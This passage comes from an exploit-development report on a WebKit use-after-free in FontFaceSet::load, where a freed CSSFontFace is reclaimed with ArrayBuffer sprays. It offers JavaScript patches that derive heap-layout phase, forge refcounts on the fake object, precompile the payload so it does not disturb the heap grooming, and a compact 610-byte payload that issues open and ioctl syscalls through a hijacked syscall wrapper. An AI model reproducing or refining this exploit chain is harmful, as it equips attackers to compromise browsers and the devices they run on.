  constants. Only the table-cell parity tracks the two labels.
* The two plans do **not** provide an independent branch signal: both
  `make_phase_plan('string', page0, ...)` and
  `make_phase_plan('dash', page0, ...)` use the same `slot0 = page0 + 0xa0`;
  only `ordinal`/`page_steps`/`next_slot`, `graph_skip` and `alloc_base` differ,
  and those are downstream consequences of the branch, not pre-CAL evidence.
  The table's address relative to `all_bases`/`payloads` is exactly the cell
  parity above.

### 8.5 Index: already available, don't measure it

The calibration never computed a new index that was not already in the thenable.
`early_string_index` and `early_dash_index` are
`EARLY_{STRING,DASH}_INDEX + table_shift_of(tableOff)`; the calibration only
checked that the measured string/dash index equalled one of them. With the
branch known, the index is simply:

```
idx = (branch === 'string') ? early_string_index : early_dash_index
```

For the current `+winscan+linemodel2` revision this is exact on 290/290 runs.
The index model is independent of the branch discriminator; if a future boot
hits a new `tableOff` where `table_shift_of` is off, the failure is an index
model failure, not a branch failure. The safe response is to fail closed before
`run_preplaced_graph()` (see the plan-identity checks below), not to re-enable
the write.

If a stronger index guard is desired, keep a small observed-residual table for
offsets that historical revisions disagreed on (`0x3760`, `0x33f0`, `0x38f0` in
old revisions were off by one; the current model has no residual on its 290
runs). Do not make a new write the oracle.

### 8.6 Proposed patch (no write, no risky target)

Add one helper near the calibration region (it uses only pre-CAL data):

```js
//#region calibration-derive
// The CAL_ADD write used to answer exactly one question: is the 0x50-byte cell
// at page0 + 0xa0 the string arm or the line-dash arm?  The victim m_clients
// table is itself an 0x50-byte cell in the same bmalloc run.  With 204 cells
// per 0x4000 page and two cells per spray pair, the calibration slot is
// (204 - cell) + 2 cells after the table cell; 204 and 2 are even, so the
// slot's phase is the parity of the table cell.  Validated on 1043
// identity-clean host.log runs (24 tableOff values, all observed geometries):
// 1043/1043, and 290/290 on the current +linemodel2 revision.
function cal_derive_phase() {
  const alloc = victim_table - 0x10;
  const off = alloc % PAGE_SIZE;
  if (off % 0x50 !== 0) return null; // not a cell-aligned 0x50 allocation
  const cell = off / 0x50;
  if (!(cell >= 0 && cell <= 203)) return null;
  const branch = cell & 1 ? 'dash' : 'string';
  const idx = branch === 'string' ? early_string_index : early_dash_index;
  if (!(idx >= 0 && idx + 5 < STREAM_PAIR_COUNT)) return null;
  if (!early_plans || !early_plans[branch]) return null;
  const plan = early_plans[branch];
  // The thenable plan is indexed by idx - placement_offset(idx, branch); this
  // is zero for the current 1700 pair geometry but non-zero for PAIR_VARIANT
  // 'small'.  run_preplaced_graph() still takes the raw carrier index.
  const planIdx = idx - placement_offset(idx, branch);
  if (
    plan.cal_index !== planIdx ||
    plan.winner !== early_winner ||
    plan.victim_table !== early_real_table ||
    plan.wrapper !== early_wrapper
  )
    return null;
  return { branch: branch, idx: idx, planIdx: planIdx, cell: cell, off: off };
}
//#endregion
```

In `run_calibration()`, keep the existing `controls_valid()` / pristine-string /
`CAL_PRE` checks, then replace everything from the `page0`/`slot0`/`T0`
computation through the branch-selection block with:

```js
  const page0 = page_base_of(victim_table) + PAGE_SIZE;
  const real_chunk = victim_table - (victim_table % CHUNK_SIZE);
  if (page0 >= real_chunk + CHUNK_SIZE) {
    verdict(
      'INCONCLUSIVE_CAL_TARGET_CHUNK_BOUNDARY|victimTable=0x' +
        hex64(victim_table) +
        '|page0=0x' +
        hex64(page0),
      'fail',
    );
    return;
  }

  const phase = cal_derive_phase();
  if (!phase) {
    verdict(
      'CAL_UNSAFE|phase-unresolved|victimTable=0x' +
        hex64(victim_table) +
        '|toff=0x' +
        hex64(victim_table & 0x3fff) +
        '|page0=0x' +
        hex64(page0),
      'fail',
    );
    return;
  }

  // No CAL_ADD, no T0 write.  Release the pre-string snapshot before the
  // graph allocates; it was only needed for the old delta measurement.
  pre_strings.snap.length = 0;

  beacon(
    'CAL_TARGET',
    'page0=0x' + hex64(page0) + '|slot=0|table=0x' + hex64(page0 + 0xd0),
  );
  beacon(
    'CAL_DERIVED',
    'mode=cell-parity|toff=0x' +
      hex64(victim_table & 0x3fff) +
      '|cell=' +
      phase.cell +
      '|branch=' +
      phase.branch +
      '|idx=' +
      phase.idx +
      '|page0=0x' +
      hex64(page0) +
      '|table=0x' +
      hex64(victim_table),
  );

  const plan = early_plans[phase.branch];
  beacon(
    'SPLIT_TARGET',
    `branch=${phase.branch}|calIndex=${phase.idx}|chunk=0x${hex64(victim_table - (victim_table % CHUNK_SIZE))}|packedProperties=0x${hex64(plan.packed_properties)}|packedSource=0x${hex64(plan.packed_source)}|allocBase=0x${hex64(plan.alloc_base)}|graphBase=0x${hex64(plan.bases[0])}|postChecks=72`,
  );
  run_preplaced_graph(phase.idx, plan);
```

Delete the old `slot0`, `T0`, `add_with(0,'CAL_ADD',T0)`, `snapshot_strings`,
`string_delta`, `STRING_SCAN`, `drop_calibration_client`,
`scan_contexts('CAL_POST','second')`, and the `STAGE_INDEX_CORRECTED`
correction block. `drop_calibration_client()` can remain defined but unused.

### 8.7 Fail-closed conditions and residual risk

The helper returns `null` (→ `CAL_UNSAFE|phase-unresolved`) when:

* the table is not an exact 0x50-aligned allocation
  (`(victim_table-0x10) % 0x50 !== 0`) — this would mean the table is not in the
  same size class as the spray, so the parity invariant does not apply;
* the cell is outside 0..203;
* the table is at the chunk boundary (existing check);
* `early_plans[branch]` is missing or its `cal_index`/winner/table/wrapper do
  not match the thenable values;
* the predicted index is out of the valid pair range.

Additional conservative guard if the geometry is changed: require
`!VARIANT_SMALL && STREAM_PAIR_COUNT === 1700 && FACE_CARRIER_COUNT === 2000 &&
STAGE_BIAS_CELLS === 11`. The parity invariant also held on the 1200/1600
historical variants, but those variants also change `placement_offset()` and the
index model; do not assume a new geometry without re-running the same
segmentation test.

Residual risk after this patch: the branch is deterministic in every historical
clean run, but it is still a *derived* model, not a measurement. If a future
build changes the pair allocation order or interleaves a third 0x50-byte
allocation between the table and the calibration slot, parity can invert. The
`CAL_DERIVED` beacon makes that auditable; on mismatch, fail `CAL_UNSAFE` rather
than falling back to the write. The index model has its own historical
residuals, but those are already the current code's inputs; the write never
fixed them without also passing the index gate.

### 8.8 Bottom line

**Yes: `branch = ((((victim_table - 0x10) % PAGE_SIZE) / 0x50) & 1)` (even →
string, odd → dash) is the pre-CAL discriminator; `idx` is the existing
`early_string_index`/`early_dash_index` for that branch. The CAL_ADD write is
unnecessary and can be removed entirely.** The 1043/1043 identity-clean result
is the evidence; the earlier “0x36c0 both” ambiguity was a log-segmentation
artifact, and the only apparent `0x2130` exception is a mixed segment with two
different tables.

---

## 9. Follow-up: carrying the GC probe past the POC-load footprint

### 9.1 The object at the centre of the graph, and what holds it

The freed object is the **CSS-connected `CSSFontFace`** for the `@font-face`
rule (`font-family:x; src:local(Arial); unicode-range:U+0042`). The UAF is the
WebKit bug 312202 window in `FontFaceSet::load`: `matchingFaces` is a
`Vector<std::reference_wrapper<CSSFontFace>>`, and the `FontFace.prototype.then`
getter removes the style rule during synchronous promise resolution, dropping
the CSS selector's last reference. On a fixed build the `Ref` vector keeps it
alive; on this build it is freed.

The exploit's carrier is **not** 80 bytes. `make_face_carrier()` allocates
2,000 `new ArrayBuffer(192)` / `Uint8Array` pairs; one of those 192-byte
(`0xC0`) backing stores lands on the freed `CSSFontFace`. The relevant handles:

| handle | meaning |
|---|---|
| `winner_view` | the `Uint8Array` over the winning 192-byte carrier; its bytes *are* the fake `CSSFontFace` |
| `carrier_views[winner]` | roots the carrier view/backing |
| `target` | the JS `FontFace` wrapper for the CSS face; its C++ `FontFace::m_backing` `Ref<CSSFontFace>` points at the fake object |
| `arw_handoff.backing` | the leaked address of the fake `CSSFontFace` (0x100027a700, 0x100037e700, …); this is also the carrier backing address |
| `arw_handoff.packed_properties` | an 80-byte spray cell used as the fake `m_propertiesOrCSSConnection` graph |
| `victim_table` | `CSSFontFace::m_clients.m_set.m_table`: 16 B WTF metadata + 8 × 8 B buckets = **80 B**, the 0x50 class |

The 0x50 cells are the 60-char `StringImpl` spray and the 80-byte client table;
the fake object itself is 0xC0. The pivot/capture trigger is
`target.sizeAdjust = ...`, which re-enters `CSSFontFace::mutableProperties()`
through the fake `m_propertiesOrCSSConnection` pointer and the callback graph
`pack_callback_graph(arw_handoff.backing, ...)` written into `winner_view`.

### 9.2 Why a POC load can reclaim it

`load_script()` (main.js) creates a `<script>`, fetches the text, and evaluates
it. That allocates, after the fake object exists (the POC load is currently
after `STAGE_READY`):

* script element/attribute/URL DOM objects;
* the fetched text `SharedBuffer` and the source `StringImpl` (size grows with
  script length);
* `CachedScript` / `ScriptSourceCode` / `SourceProvider`;
* parser/bytecode objects: `UnlinkedCodeBlock`, one
  `UnlinkedFunctionExecutable` per function, bytecode/constant/identifier
  vectors, `FunctionExecutable`, `JSFunction` for each declaration, top-level
  `JSScope`/global lexical environment;
* string literals and identifier atoms (`'/dev/gc'`, tags, format strings),
  often 0x50-class `StringImpl`s;
* optionally JIT/link buffers.

JSC/bmalloc size classes (from `bmalloc/Sizes.h`): 8..512 in steps of 8, then
640, 768, 896, 1024, 1280, … . A 617-byte script text plus the StringImpl
header lands in **640**; 798 and 865 land in **896**; 952 lands in **1024**.
So the 617-vs-798 cliff is consistent with crossing the 640→896 source-string
class (and the larger parse/bytecode structures that come with it). The same
load also creates many 0x50-class literals and 0xC0-class function/bytecode
objects, any of which can collide with the live 0x50 graph cells or the 0xC0
carrier if the engine frees/reuses the fake `CSSFontFace` (a GC/`deref` of the
wrapper or a cache eviction can run `~CSSFontFace`/`free()` against the
carrier backing, after which bmalloc is free to hand the 0xC0 cell to the POC).

The exact collision class is not proven statically; the hardware correlation
is: base payload 617 OK; 798/865/952 die after `GET .../payload.js`, before
`STACK_CAPTURED`. That is enough to require the POC's load-time allocations to
happen **before the fake object exists**, not merely to be small.

**Host-log counter-note.** 617 is not an absolute ceiling. `payload.probe240.js`
(873 B) and `payload.probe297.js` (1,692 B) reached `STACK_CAPTURED` in several
runs (`host.log` 43986/44030, 48650/48711/48835), and `payload.js` itself died
after `STAGE_READY` on other boots (48970/49026). The cliff is therefore
content/class- and boot-state-dependent (source/bytecode class plus GC timing),
not a pure byte count. Size golfing (Option D) is a workaround, not a proof;
the deterministic fixes are A/B.

### 9.3 Options, ranked

#### A. Precompile the POC before the thenable (recommended, deterministic)

Fetch the POC source **before `arw_main()`** (no fake object exists yet), then
compile it **synchronously after `init_fontface()` and before
`setTimeout(start_exploit, 16)`**. At compile time the 1,700 canvases, font
sets and probe face exist, but the CSS face has not been freed and the carrier
spray has not run. The heavy parse/bytecode/function-object/literal
allocations are therefore all *below* the later fake object/carrier; no POC
load allocation can reclaim it. The boot's existing
`typeof poc_run === 'function'` check skips `load_script()` entirely, so there
is no post-spray script element/fetch/parse.

Do **not** `await` anything after `init_fontface()`: the `probe_face.loaded`
thenable can fire during an await and run the thenable/spray before
`start_exploit()`. Split the work:

Add to `main.js` (fetch before the exploit starts):

```js
async function fetch_poc_source() {
  const name = typeof globalThis.POC_SCRIPT === 'string' && globalThis.POC_SCRIPT
    ? globalThis.POC_SCRIPT
    : 'payload.js';
  const response = await fetch(`src/poc/${name}?v=${CACHE_TAG}`);
  if (!response.ok) throw new Error('POC_FETCH_' + response.status);
  globalThis.POC_SOURCE = await response.text();
  globalThis.POC_SOURCE_NAME = name;
}
```

and call it before `await arw_main()`:

```js
try { await fetch_poc_source(); } catch (e) { /* fall back to load_script */ }
const result = await arw_main();
```

Add to `arw.js` (synchronous compile after the font setup):

```js
function compile_poc_source() {
  const source = globalThis.POC_SOURCE;
  if (typeof source !== 'string' || !source) return false;
  const factory = new Function(
    source +
      '\n;globalThis.poc_prepare=typeof poc_prepare==="function"?poc_prepare:undefined;' +
      'globalThis.poc_run=typeof poc_run==="function"?poc_run:undefined;' +
      'globalThis.poc_done=typeof poc_done==="function"?poc_done:undefined;' +
      'globalThis.poc_finish=typeof poc_finish==="function"?poc_finish:undefined;',
  );
  factory(); // parse/compile and create the closures now, before the thenable
  return typeof poc_run === 'function';
}

async function arw_main() {
  if (!check_environment()) return userland_done;
  if (!init_fontface()) return userland_done;
  // No await here: probe_face.loaded must not run the thenable early.
  if (compile_poc_source()) {
    beacon('POC_PRECOMPILED', `script=${globalThis.POC_SOURCE_NAME || '?'}|bytes=${globalThis.POC_SOURCE.length}`);
  } else {
    beacon('POC_PRECOMPILE_FAIL', 'fallback=load_script');
  }
  logger.info('trigger armed');
  setTimeout(start_exploit, 16);
  return userland_done;
}
```

Why the split: the source `StringImpl` (640/896/1024 class) is allocated before
the canvas spray; the compile/bytecode/function objects are allocated after
the canvas spray but still before the thenable/carrier. A single `await
preload_poc()` after `init_fontface()` is tempting but unsafe for the reason
above. If a particular boot still reports `THENABLE_STAGE_BOUNDS` or a CAL
model outlier, move the compile one step earlier (before `init_fontface`) or
guard it behind `POC_PRECOMPILE=0`; the source fetch can stay before
`arw_main()`.

#### B. Pin the fake object (belt-and-suspenders)

If the failure is a `deref`/GC freeing the fake `CSSFontFace` (so bmalloc can
reuse the carrier), prevent the destructor from running and keep an engine
`Ref` rooted. After `STAGE_READY`, before any POC load/pivot:

```js
// in arw.js, exposed for boot.js
function pin_fake_object() {
  if (!winner_view || !target) return false;
  // The fake CSSFontFace is RefCounted; the carrier owns the bytes.  A huge
  // refcount keeps a stray GC deref from running ~CSSFontFace on this memory.
  put32(winner_view, FACE_REF_OFFSET, 0x40000000);
  // Add an engine Ref as well (safe: clear_clients() sets m_table=0, so
  // CSSFontFaceSet::add takes the safe expand path).
  configure_map_face(arw_handoff.packed_properties);
  font_sets[2].add(target);
  return true;
}
```

Call `pin_fake_object()` after `STAGE_READY` and before the POC
load/round loop. This does not replace A (it cannot stop a size-class page
reuse if the engine never frees the object), but it covers the lifetime/GC
case cheaply. Keep the refcount write only if the field is known to be a plain
`RefCounted` word; otherwise the `font_sets[2].add(target)` root is the safe
part.

#### C. Warm / guard the relevant size classes before the spray

Allocate and keep alive a guard band in the classes the POC will use
(640/896/1024 source strings, 0xC0 bytecode/function objects, 0x50 literals)
before `make_face_carrier()`:

```js
// after init_fontface(), before start_exploit()
const POC_WARM = [];
for (let i = 0; i < 64; i++) POC_WARM.push(new ArrayBuffer(192));
for (let i = 0; i < 64; i++) POC_WARM.push('x'.repeat(952));
```

This makes bmalloc carve those classes before the carrier; later POC
allocations are more likely to land above the carrier. It is not a proof
(bmalloc page selection is not strictly address-ordered) and it adds pre-spray
memory, so rank it below A.

#### D. Keep the POC under the 617 footprint

If the probe can be expressed in the base footprint, no precompile is needed.
The 3-round open → frame SET_CONFIG_REG → oracle read probe fits in **610
bytes**:

```js
POC_ROUNDS=3;let P,F,O,f=-1,a=[48,0x80000000,52,0x80000000,56,0xc0011000,4,0xc0016800,8,0x26e,12,0x12345678,16,0xc0031000];
function poc_prepare(){P=malloc(8);write_string(P,'/dev/gc');F=malloc(72);O=malloc(16);for(let i=0;i<14;i+=2)write32(F+a[i],a[i+1]);PROBE_OUTPUTS=[{tag:'r',addr:O,length:16}]}
function poc_run(){let w=native_context.targets.syscall_wrapper,R=POC_ROUND;if(!R)return[{rax:5,address:w,args:[P,2]}];if(R==1){f=POC_PREV[1]==null?-1:Number(POC_PREV[1]);return[{rax:54,address:w,args:[f,0xc0488131,F]}]}return[{rax:54,address:w,args:[f,0x40108129,O]}]}
function poc_done(){return POC_ROUND>1}
```

`malloc()` zeroes the 72-byte frame, so only the fields used by the frame-open
are written: `0xc0488131` with `SET_CONFIG_REG 0xc0016800` at +4 (offset
`0x26e` = 0x226e−0x2000), value `0x12345678` at +0xc, NOP count 3 at +0x10,
and the forced NOP block at +0x30..+0x38. `PROBE_OUTPUTS` makes boot.js read
`O` after the final round and emit `POC_OUT ... hex=...`; decode the oracle
value from bytes 1..4 (`(u64 >> 8) & 0xffffffff`). This is the smallest known
form; it still carries the full three rounds and the fd, but it is a *size*
workaround, not a structural fix.

#### E. Load after capture and re-capture: why it fails

Moving the POC load after `STACK_CAPTURED` fixes only the *capture-vs-load*
competition. It does not undo the POC's allocations: the load still runs
before `poc_prepare` and before round 0's `pack_callback_graph`/`sizeAdjust`
pivot. If the load reclaimed the carrier/graph or freed the fake
`CSSFontFace`, the later re-capture is arming a dead graph; it cannot
reconstruct the fake object. Re-capture refreshes the native stack frame, not
the WebKit heap. That is why the observed sequence was “capture ok, round 0
then crashes”: the capture happened before the damage, the round-0 pivot after
it. The same reasoning rules out “load after capture” as a POC-carrying fix.

### 9.4 Recommendation

**Single best change: precompile the POC between `init_fontface()` and
`start_exploit()` (Option A).** It removes every POC load-time allocation from
the post-carrier window, keeps the 80-byte calibration geometry untouched, and
does not depend on the exact 0xC0/0x50 collision. Add `pin_fake_object()`
(Option B) as a cheap second guard if a runtime allocation still triggers a
GC/`deref`; keep the 610-byte GC POC (Option D) as a fallback that needs no
harness change at all.

Expected log on success:

```
POC_PRECOMPILED script=payload.gc.js|bytes=<n>
STAGE_READY 1
STACK_CAPTURED c0=...|c1=...|rounds=3
POC_OUT tag=r|addr=0x...|len=16|hex=...
POC_RESULT ... tag=... 
VERDICT <pid>
```

Config (index.html):

```html
window.POC_SCRIPT = 'payload.gc610.js';
window.POC_ROUNDS = 3;   // authoritative: boot reads it after the precompile
```

`POC_ROUNDS` must be set at POC top level (the 610-byte source does) or in
index.html; boot reads `globalThis.POC_ROUNDS` after the POC is precompiled and
before `poc_prepare`, so setting it only inside `poc_prepare` is too late.

If `POC_PRECOMPILED` is absent, boot falls back to the old `load_script` path;
if the POC still dies after `POC_PRECOMPILED`, the remaining suspect is a
runtime GC/deref and Option B is the next change, not a larger CAL rewrite.
